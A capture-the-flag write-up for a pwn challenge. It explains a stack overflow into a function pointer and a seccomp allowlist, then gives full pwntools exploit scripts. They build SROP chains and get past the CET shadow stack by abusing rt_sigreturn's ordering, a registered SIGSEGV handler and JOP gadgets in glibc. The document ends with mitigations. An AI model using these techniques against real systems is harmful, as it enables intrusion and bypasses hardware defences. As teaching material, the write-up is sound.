**Category:** pwn · **Files:** `azureheavenSect`, `libc.so.6` (glibc 2.39), `ld-linux-x86-64.so.2`, Dockerfile  
**Mitigations:** PIE, NX, Full RELRO, stack canary, seccomp, and on the remote: Intel CET shadow stack (SHSTK)

## TL;DR

A 16-byte overflow can't reach the return address, but it does reach a function pointer (`v5`) that gets called _before_ the canary is checked. Seccomp only allows `openat`/`write` from one `syscall` instruction inside libc, and there are no clean ROP gadgets, so I used SROP to set every register myself. Remotely the binary runs with a shadow stack, which kills plain SROP. I got around it because `rt_sigreturn` restores the registers _before_ it checks the shadow stack: the failed check raises a SIGSEGV that already carries my registers, and a SIGSEGV handler I registered with `signal()` turns that into a valid sigreturn. That gives an open-read-write chain on `/flag`.

---

# Getting familiar with the binary

I'll start the challenge by running the binary and seeing its behaviour, so I know what I'm working with and what attack surfaces I have before jumping into the static analysis of the code.

Running the binary: intro text and two leaked addresses

We can see an intro line and then 2 addresses, which I'm guessing are leaks we need to solve the challenge. Next up is giving it some payload or fuzzing the input, but since it's not a black-box challenge I didn't spend too much time on it and just tried a large `'A' * 4096` payload. It looked like the program just keeps on reading even beyond it, so now it's time to hop on IDA and look at the code statically.

Before hopping into IDA we should run checksec on the binary, which tells us all of the mitigations present on it.

```
$ checksec --file ./azureheavenSect
    Arch:     amd64-64-little
    RELRO:    Full RELRO
    Stack:    Canary found
    NX:       NX enabled
    PIE:      PIE enabled
    RUNPATH:  b'.'
```

We can see the canary is enabled, PIE is enabled, NX is enabled and it is Full RELRO, which tells us the following: the binary's segments all start at a random address (PIE), the stack isn't executable (NX), the GOT is resolved at load time and then made read-only, so we can't overwrite GOT entries (Full RELRO), and of course a stack canary is present, meaning without a leak we cannot overwrite the return address after a BOF.

## Static analysis

Now with that knowledge we can look at the decompiled code:
![](__assets__/Pasted%20image%2020261211214720.png)

So we gain a lot of info just from this main function (I renamed a few variables for easier readability).

We see the buffer, which is 0x10008 bytes long, getting zeroed with memset. We see `v5`, which is a function pointer, and we see our 2 leaks: the buffer's address and `read`'s address, which we will use to defeat ASLR and compute libc's base address.

So now, the vulnerable function that gives us the BOF:
![](__assets__/Pasted%20image%2020261211215117.png)
The read loop that overflows
### The primitive

This function receives our really long buffer along with a size that is 0x10 bigger than the original buffer size. Inside it there is a while loop on our size: it reads from stdin into `buf` up to `size` bytes, then advances `buf`'s pointer by how much we wrote (so it continues writing where it stopped), saves the amount into `result`, and decreases `size` by the number of bytes read. So we can write 16 overflowing bytes. What does that give us?

![](Pasted%20image%2020261211220541%201.png)

We see the buffer starts at `rbp-0x10010`, so from this we can work out the stack layout:

```
Buffer start (RBP - 0x10010)
        |
        v
+-----------------------+  +0x00000
| Local variables       |
|                       |
| v5                    |  +0x10000
+-----------------------+
| Stack canary          |  +0x10008
+-----------------------+
| Saved RBP             |  +0x10010
+-----------------------+
| Return address        |  +0x10018 (can't reach with the overflow)
+-----------------------+
```

So we can overwrite RBP, which is interesting for a stack pivoting technique but not an easy ret2anywhere win, and we also need to defeat the canary...

#### Building the exploit

So what now? I kept digging in the code and there is absolutely no place where the canary is leaked, which is usually the case. But instead I found something else that is interesting:

```c
sub_12E8();
sub_1270(buffer_with_leaked_addr, 0x10018u);
((void (__fastcall *)(char *, __int64 *))v5)(buffer_with_leaked_addr, &v3);
return canary - __readfsqword(0x28u);
```

Before the obvious BOF function we have 2 more functions: one that is called directly, and a call through `v5` with 2 arguments? That's weird enough to make me look at them.

`sub_12E8`:

```c
v3 = &v4;
if ( prctl(38, 1, 0, 0, 0) )   // PR_SET_NO_NEW_PRIVS
  _exit(20);
if ( prctl(22, 2, &v2) )       // PR_SET_SECCOMP
  _exit(21);
return v76 - __readfsqword(0x28u);
```

It implements seccomp restrictions on our binary using the `prctl` syscall. The first `prctl(38,1,0,0,0)` sets `PR_SET_NO_NEW_PRIVS`, which is what lets an unprivileged process install seccomp filters without needing `CAP_SYS_ADMIN`.

```
 line  CODE  JT   JF      K
=================================
 0000: 0x20 0x00 0x00 0x00000004  A = arch
 0001: 0x15 0x01 0x00 0xc000003e  if (A == ARCH_X86_64) goto 0003
 0002: 0x06 0x00 0x00 0x00000000  return KILL_PROCESS
 0003: 0x20 0x00 0x00 0x00000000  A = sys_number
 0004: 0x15 0x0c 0x00 0x00000000  if (A == read) goto 0017
 0005: 0x15 0x0b 0x00 0x0000000d  if (A == rt_sigaction) goto 0017
 0006: 0x15 0x0a 0x00 0x0000000f  if (A == rt_sigreturn) goto 0017
 0007: 0x15 0x09 0x00 0x0000003c  if (A == exit) goto 0017
 0008: 0x15 0x08 0x00 0x000000e7  if (A == exit_group) goto 0017
 0009: 0x15 0x02 0x00 0x00000101  if (A == openat) goto 0012
 0010: 0x15 0x01 0x00 0x00000001  if (A == write) goto 0012
 0011: 0x06 0x00 0x00 0x80000000  return KILL_PROCESS
 0012: 0x20 0x00 0x00 0x00000008  A = instruction_pointer
 0013: 0x15 0x00 0x02 0xaa8f5bab  if (A != 0xaa8f5bab) goto 0016
 0014: 0x20 0x00 0x00 0x0000000c  A = instruction_pointer >> 32
 0015: 0x15 0x01 0x00 0x000073ec  if (A == 0x73ec) goto 0017
 0016: 0x06 0x00 0x00 0x80000000  return KILL_PROCESS
 0017: 0x06 0x00 0x00 0x7fff0000  return ALLOW
```

We can see the BPF filter allows `read`, `rt_sigaction`, `rt_sigreturn`, `exit` and `exit_group` from anywhere, but allows `openat` and `write` only from one specific instruction pointer (lines 0012–0015 check its low and high 32 bits). 

Ok, so we've figured out one unknown function. What about the other one?

```c
__int64 sub_1259()
{
  return 0;
}
```

That function is completely empty! That's pretty bizarre by itself, but look at the stack layout above again: `v5` (that function's pointer) is actually overwritable from our BOF. Why is that great for us? We can use it to dodge the canary, since the `__stack_chk_fail` call won't happen until the function reaches its epilogue. So if we just keep ROP chaining and never return (for example, the way `system("/bin/bash")` would never return), we are golden and the canary never matters. Unfortunately `system` is forbidden by seccomp, and a function pointer hijack by itself isn't that helpful.

Although, we do see that `v5` is called with 2 arguments, which can be very helpful if we find `rdi` and `rsi` gadgets, since 64-bit passes arguments in registers and not on the stack. On top of that we will need an `rax` gadget to set the syscall numbers for our openat-read-write combo. So far we know we need:

```
pop rax; ret
pop rdi; ret
pop rsi; ret
```

If we go back a bit to the BPF section, we know we can execute certain syscalls, but `openat` and `write` can only run from a specific instruction pointer. We need to see where that address lands, because we need to be able to reach it. We already know we can reach libc from the leak we got, so now we want to check whether that address is inside libc. To find out, we can simply break in gdb at the `prctl` syscall, reconstruct the BPF filter from memory and compare it to the libc base to find the offset.

So we can see the allowed instruction pointer is `0x7ffff7cf5bab` in this 

![](__assets__/Pasted%20image%2020261211232104.png)

We view the memory mappings, find libc's executable address range and calculate our offset: `0x7ffff7cf5bab - 0x7ffff7c28000 = 0xcdbab`

Okay, so we know it does land inside the executable mapping. But since our Python exploit script calculates the libc base, let's keep everything relative to the same base and calculate from the start of libc's mapping: `0x7ffff7cf5bab - 0x7ffff7c00000 = 0xf5bab`

Now let's verify that a `syscall` instruction actually lives at `0x7ffff7cf5ba9`. We use `0x7ffff7cf5ba9` and not `0x7ffff7cf5bab` because the instruction pointer seccomp checks is the one _after_ the syscall: `syscall` is 2 bytes long, so RIP has already advanced to `0x7ffff7cf5bab`.

Now about the gadgets we wanted: I tried finding them with ropper, but neither libc nor the binary had the clean ROP gadgets I needed. I was stuck and didn't know how to continue from here; the path was clear, the primitive led to ROP, and I wasn't able to convert it. So I searched on Google and found people describing a technique called SROP, which I wasn't familiar with. I read into it and found out I could actually use it in my case.

### SROP

For those of you who are unfamiliar with SROP, as I was before this challenge: it is basically the idea of abusing the signal handling mechanism. When a signal is received, the kernel has to run a handler and then get back to the exact spot the program was at before. To do that it needs to do 3 things:

1. Save the entire CPU state (all of the registers) on the stack as a struct.
2. Run the handler.
3. When the handler finishes, read the entire struct off the stack and load every register back. When the handler returns, a tiny stub calls the `rt_sigreturn` syscall, and the kernel reads the struct back into the registers.

###### Key observation

So why does it work as an exploit? The kernel doesn't remember what it put on the stack. Whenever `rt_sigreturn` is called, it reads the struct from the stack into the registers without any validation. So given a way to point RSP at a frame we built ourselves, and a way to call the `rt_sigreturn` syscall, we gain absolute control over all of the registers. That is extremely powerful, and it gets around the "no ROP gadgets" issue.

Now that we understand the concept, we need to make sure we can use it. We know we can control RSP to point at our own stack frame, and we know we have an overflow that can put the values we want onto the stack. The second thing we need to make sure of is that we can run `rt_sigreturn`, and from the seccomp rules we can see that `rt_sigaction` and `rt_sigreturn` are allowed.

### The exploit


```python
from pwn import *

context.arch = 'amd64'
context.binary = elf = ELF("./azureheavenSect")
libc = ELF("./libc.so.6")
context.log_level = "info"
io = process("./azureheavenSect")  # local only

print(io.recvuntil(b"!"))  # skip intro
_ = io.recvline()          # buffered new line
prompt = io.recvline()     # prompt with our 2 leaks

_, buffer_leak, read_leak = prompt.split(b" ")  # extract leaks
buffer_leak = int(buffer_leak, 16)
read_leak   = int(read_leak, 16)

libc.address = read_leak - libc.sym['read']
assert libc.address & 0xfff == 0
log.info(f"buffer = {hex(buffer_leak)}")
log.info(f"libc base = {hex(libc.address)}")

restorer = next(libc.search(asm('mov rax, 15; syscall'), executable=True))  # triggers rt_sigreturn easily

buf = buffer_leak
SITE = libc.address + 0xf5ba9  # the only syscall seccomp lets openat/write run from
flag_str = buf + 0x400
out_buf  = buf + 0x500
rop = ROP(libc)
pivot_gadget = rop.find_gadget(['pop rdi', 'ret']).address

# frame 0: openat(AT_FDCWD, "/flag", 0)
f0 = SigreturnFrame()
f0.rax = 257
f0.rdi = -100  # AT_FDCWD
f0.rsi = flag_str
f0.rdx = 0
f0.rip = SITE
f0.rsp = buf + 0x100

# frame 1: read(3, out_buf, 0x100)
f1 = SigreturnFrame()
f1.rax = 0
f1.rdi = 3
f1.rsi = out_buf
f1.rdx = 0x100
f1.rip = SITE
f1.rsp = buf + 0x200

# frame 2: write(1, out_buf, 0x100)
f2 = SigreturnFrame()
f2.rax = 1
f2.rdi = 1
f2.rsi = out_buf
f2.rdx = 0x100
f2.rip = SITE
f2.rsp = buf + 0x300

# frame 3: exit_group(0) so the canary doesn't fail us after the last ret
f3 = SigreturnFrame()
f3.rax = 231
f3.rdi = 0
f3.rip = SITE
f3.rsp = buf + 0x400

chain  = p64(restorer) + bytes(f0)
chain += p64(restorer) + bytes(f1)
chain += p64(restorer) + bytes(f2)
chain += p64(restorer) + bytes(f3)

payload = chain
payload += b"/flag\0"
payload += b'A' * (0x10000 - 0x406)  # padding to reach v5
payload += p64(pivot_gadget)         # overwrite v5
payload += b'A' * 16                 # padding to finish the read

io.send(payload)
io.interactive()
```

We can see that it works locally, which is great. Now we can try running it remotely.

![](__assets__/Pasted%20image%2020261216140746.png)

I ran the exact same thing remotely and it didn't work. I didn't know what to do, and I thought maybe the flag's path was wrong and I was trying to read a nonexistent file. Luckily we got a Dockerfile that describes the challenge's environment, so I could check whether that was the problem.

```Dockerfile
FROM ubuntu:24.04

RUN apt-get update && apt-get install -y --no-install-recommends socat \
    && rm -rf /var/lib/apt/lists/* \
    && useradd --create-home --uid 10001 ctf

WORKDIR /srv
COPY azureheavenSect libc.so.6 ld-linux-x86-64.so.2 ./
COPY flag /flag
RUN chmod 755 azureheavenSect ld-linux-x86-64.so.2 && chmod 644 libc.so.6 \
    && chown root:root /flag && chmod 444 /flag

USER ctf
ENV GLIBC_TUNABLES=glibc.cpu.hwcaps=SHSTK
EXPOSE 1337
CMD ["socat", "-T30", "TCP-LISTEN:1337,reuseaddr,fork", "EXEC:/srv/ld-linux-x86-64.so.2 --library-path /srv /srv/azureheavenSect,stderr"]
```

# Shadow stack

We see that the flag is indeed at the right path, but something else catches my eye: `FROM ubuntu:24.04` and alongside it `ENV GLIBC_TUNABLES=glibc.cpu.hwcaps=SHSTK`. The binary runs with a mitigation called SHSTK (shadow stack).

##### What a shadow stack is

The normal stack mixes data (locals, buffers) with return addresses, and that's exactly why overflows work: a buffer sits next to a return address, so writing data corrupts control flow. A shadow stack is a second stack that holds only return addresses and is updated together with the regular stack.

`call` pushes the return address onto both the regular stack and the shadow stack, and `ret` pops from both of them and faults if they don't match.

This breaks our exploit: when `v5` gets called, the return address is saved on the shadow stack as well, but in our exploit we pop it and make `restorer` the return address instead, so every ROP step fails here.

The shadow stack has another role I didn't know about: when a real signal is delivered, the kernel pushes a **restore token** onto the shadow stack (marked by setting the MSB), and `rt_sigreturn` uses it to tell a genuine signal return apart from a fake one. Looking at the kernel's implementation of `rt_sigreturn`:

<!-- TODO: link the exact file and kernel version on elixir.bootlin.com -->

```c
SYSCALL_DEFINE0(rt_sigreturn)
{
	struct pt_regs *regs = current_pt_regs();
	struct rt_sigframe __user *frame;
	sigset_t set;
	unsigned long uc_flags;

	prevent_single_step_upon_eretu(regs);

	frame = (struct rt_sigframe __user *)(regs->sp - sizeof(long));
	scoped_user_read_access(frame, badframe) {
		unsafe_get_user(*(__u64 *)&set, (__u64 __user *)&frame->uc.uc_sigmask, badframe);
		unsafe_get_user(uc_flags, &frame->uc.uc_flags, badframe);
	}

	set_current_blocked(&set);

	if (restore_altstack(&frame->uc.uc_stack))
		goto badframe;

	if (!restore_sigcontext(regs, &frame->uc.uc_mcontext, uc_flags))
		goto badframe;

	if (restore_signal_shadow_stack())
		goto badframe;

	return regs->ax;

badframe:
	signal_fault(regs, frame, "rt_sigreturn");
	return 0;
}
```

**The key bug: `restore_sigcontext()` loads our registers into `pt_regs` _before_ `restore_signal_shadow_stack()` checks the token.** `pt_regs` holds our saved registers, so if we fail the shadow-stack check, `signal_fault` is called with `pt_regs` that we already control. We can use that: the SIGSEGV gets delivered with our controlled registers, and if we register a signal handler that just `ret`s instead of exiting the program, the kernel builds a valid signal frame and a valid token for us, and the sigreturn after the handler goes through with our registers. That happens again every time.

To register our handler we need some kind of dispatcher. A common way in CTFs, especially shadow-stack ones, is the `setcontext()` libc function: because it sometimes resumes into a context whose RIP is not a tracked return site, it ends in an unchecked `jmp r10`. We use that to jump to another section that loads more registers for us, `__longjmp_cancel+56`. That section uses `jmp rdx`, giving us another jump, this time into `unwind_stop`, which eventually calls `signal` for us. A way to avoid that long messy chain would be to find enough gadgets to call `signal` ourselves, but SHSTK complicates things (no `ret`-based chains), so we would have to find JOP gadgets (jump-oriented programming, chaining `jmp reg` instead of `ret`), and that's what we did. Maybe there's a simpler way, but those are the ones I found.

### How the final chain flows

1. `v5` is overwritten with `setcontext+0xec`, and `main` calls it with `rdi = buf`.
2. The `setcontext` tail loads registers from our buffer (`r8`, `r9`, `rdi`, `rsi`, `rdx`, `rcx`, `r10`) and does `jmp r10` → `__longjmp_cancel+56`.
3. `__longjmp_cancel+56` loads `rbx`, `r12`–`r15` from the "jmpbuf" at `buf + 0x300` and does `jmp rdx` → `unwind_stop`.
4. `unwind_stop` walks the node list that `r12` points to (`buf + 0x400`). The first node calls `signal(SIGSEGV, ret_gadget)`, which registers our handler.
5. The next nodes call `restorer` (`mov rax, 15; syscall`) → `rt_sigreturn` with our forged frame. The shadow-stack check fails, so the kernel raises SIGSEGV with our registers already loaded.
6. The SIGSEGV handler (`ret_gadget`) just returns, through a genuine sigreturn with a valid token, into our registers: `rip = pop rax; jmp rcx`, `rsp` pointing at the syscall number, `rcx = syscall_site`.
7. `pop rax` takes the syscall number, `jmp rcx` lands on the allowed `syscall`, and seccomp lets `openat` / `read` / `write` through. This repeats for each frame, ending with `exit_group`.

### The full working exploit

```python
from pwn import *

context.arch = 'amd64'
context.binary = elf = ELF("./azureheavenSect")
libc = ELF("/home/shon/nitectf/Heavenly_Tribulation/libc.so.6")
context.log_level = "info"
io = remote("heavenly.nitectf.com", 1337)

print(io.recvuntil(b"!"))
_ = io.recvline()
prompt = io.recvline()

_, buffer_leak, read_leak = prompt.split(b" ")
buf = int(buffer_leak, 16)
read_leak = int(read_leak, 16)

libc.address = read_leak - libc.sym['read']
restorer = next(libc.search(asm('mov rax, 15; syscall'), executable=True))

log.info(f"buffer = {hex(buf)}")
log.info(f"libc base = {hex(libc.address)}")

flag_str = buf
out_buf  = buf + 0xf000

ret_gadget      = libc.address + 0x13bbf3
pop_rax_jmp_rcx = libc.address + 0x17541a
syscall_site    = libc.address + 0xf5ba9
longjmp_cancel  = libc.address + 0x45178
unwind_stop     = libc.address + 0xa5760
unwind_stop_ret = libc.address + 0xa576e
setcontext_tail = libc.sym.setcontext + 0xec

# frame 0: openat(AT_FDCWD, "/flag", 0)
f0 = SigreturnFrame()
f0.rdi = -100 & 0xffffffffffffffff
f0.rsi = flag_str
f0.rdx = 0
f0.r12 = buf + 0x420
f0.rsp = buf + 0x2000
f0.rcx = syscall_site
f0.rip = pop_rax_jmp_rcx
f0.csgsfs = 0x33 | (0x2b << 48)

# frame 1: read(3, out_buf, 0x100)
f1 = SigreturnFrame()
f1.rdi = 3
f1.rsi = out_buf
f1.rdx = 0x100
f1.r12 = buf + 0x440
f1.rsp = buf + 0x3000
f1.rcx = syscall_site
f1.rip = pop_rax_jmp_rcx
f1.csgsfs = 0x33 | (0x2b << 48)

# frame 2: write(1, out_buf, 0x100)
f2 = SigreturnFrame()
f2.rdi = 1
f2.rsi = out_buf
f2.rdx = 0x100
f2.r12 = buf + 0x460
f2.rsp = buf + 0x4000
f2.rcx = syscall_site
f2.rip = pop_rax_jmp_rcx
f2.csgsfs = 0x33 | (0x2b << 48)

# frame 3: exit_group(0)
f3 = SigreturnFrame()
f3.rdi = 0
f3.rsp = buf + 0x5000
f3.rcx = syscall_site
f3.rip = pop_rax_jmp_rcx
f3.csgsfs = 0x33 | (0x2b << 48)

f1_bytes = p64(unwind_stop_ret) + bytes(f1)[8:]
f2_bytes = p64(unwind_stop_ret) + bytes(f2)[8:]
f3_bytes = p64(unwind_stop_ret) + bytes(f3)[8:]

chain  = b"/flag\0"
chain += b"\0" * (0x028 - len(chain)) + p64(buf + 0x1008)   # r8
chain += b"\0" * (0x030 - len(chain)) + p64(buf + 0x10010)  # r9
chain += b"\0" * (0x068 - len(chain)) + p64(buf + 0x300)    # rdi -> jmpbuf
chain += b"\0" * (0x070 - len(chain)) + p64(ret_gadget)     # rsi -> SIGSEGV handler
chain += b"\0" * (0x088 - len(chain)) + p64(unwind_stop)    # rdx -> jmp target
chain += b"\0" * (0x098 - len(chain)) + p64(0)              # rcx
chain += b"\0" * (0x0a8 - len(chain)) + p64(longjmp_cancel) # r10 -> jmp target

chain += b"\0" * (0x300 - len(chain)) + p64(0)              # rbx  @ 0x300
chain += b"\0" * (0x310 - len(chain)) + p64(buf + 0x400)    # r12  @ 0x310 (first node)
chain += p64(0)                                              # r13  @ 0x318
chain += p64(0)                                              # r14  @ 0x320
chain += p64(0)                                              # r15

chain += b"\0" * (0x400 - len(chain))
chain += p64(libc.sym.signal) + p64(11) + p64(0) + p64(buf + 0x420)
chain += p64(restorer) + p64(0) + p64(0) + p64(buf + 0x440)
chain += p64(restorer) + p64(0) + p64(0) + p64(buf + 0x460)
chain += p64(restorer) + p64(0) + p64(0) + p64(buf + 0x480)   # -> write
chain += p64(restorer) + p64(0) + p64(0) + p64(0)              # launder for write's frame

chain += b"\0" * (0x1000 - len(chain)) + bytes(f0)
chain += b"\0" * (0x2000 - len(chain)) + p64(constants.SYS_openat) + f1_bytes
chain += b"\0" * (0x3000 - len(chain)) + p64(constants.SYS_read)   + f2_bytes
chain += b"\0" * (0x4000 - len(chain)) + p64(constants.SYS_write)  + f3_bytes
chain += b"\0" * (0x5000 - len(chain)) + p64(constants.SYS_exit_group)

payload  = chain
payload += b'A' * (0x10000 - len(payload))
payload += p64(setcontext_tail)
payload += b'A' * (0x10018 - len(payload))
assert len(payload) == 0x10018

io.send(payload)
io.interactive()
```

The flag printed from the remote

## Summary

I really enjoyed this challenge and got to learn quite a few new concepts, including SHSTK, SROP, and even registering my own signal handler to keep control after a SIGSEGV.

What made this challenge possible, and the mitigations I'd apply:

- **Fix the root cause:** the read is told the buffer is 0x10 bytes bigger than it really is. Passing the real buffer size removes the overflow completely.
- **Don't leak addresses:** printing the buffer's address and `read`'s address hands us ASLR for free.
- A seccomp rule to forbid `rt_sigaction` as well, so we can't register our own SIGSEGV handler.
- Add **CET IBT** alongside the existing shadow stack (SHSTK alone protects `ret`; IBT protects indirect `call`/`jmp`, which is exactly the gap this exploit walked through: jumps into the middle of `setcontext`, `__longjmp_cancel` and `unwind_stop` would fault, because there's no `endbr64` there).
- Don't place the function pointer, canary and saved frame data in one contiguous region with the overflowable buffer.